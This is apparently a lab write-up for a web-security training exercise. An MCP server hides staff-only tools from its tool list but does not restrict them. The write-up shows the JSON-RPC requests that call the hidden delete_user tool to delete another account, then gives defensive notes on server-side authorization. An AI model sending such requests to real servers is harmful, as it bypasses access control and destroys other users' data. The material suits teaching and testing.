# Lab 04 — MCP server hides tools without restricting them

> **—** · [Official lab](https://portswigger.net/web-security/mcp/lab-mcp-server-hides-tools-without-restricting-them)

**Entry point:** staff-only tools hidden from `tools/list` · **Auth:** API key as `Bearer` token

## Goal

Delete the user `carlos` through the shop's MCP server at `/mcp`. Log in with
`wiener:peter`.

## Solution

1. Log in to your account and copy the API key shown on the **My account** page.
2. In Burp Repeater, send an `initialize` request to `/mcp` with your API key:

```
POST /mcp HTTP/1.1
Content-Type: application/json
Accept: application/json, text/event-stream
Authorization: Bearer YOUR-API-KEY

{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"repeater","version":"1.0"}}}
```

   In the response, the server's `instructions` say that **staff accounts can
   manage customers with `list_users` and `delete_user`**.
3. Send a `tools/list` request — neither `list_users` nor `delete_user` appears.
4. Call the hidden tool directly anyway:

```
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

The server only filtered the tool list — it never checks your role when the
tool is called. `carlos` is deleted — lab solved.

## Notes

- **Hiding ≠ restricting**: filtering the advertised list is UX, not access
  control. The authorization check has to happen server-side on every call.
- The `initialize` response's `instructions` field often leaks privileged
  functionality that `tools/list` hides — always read both.
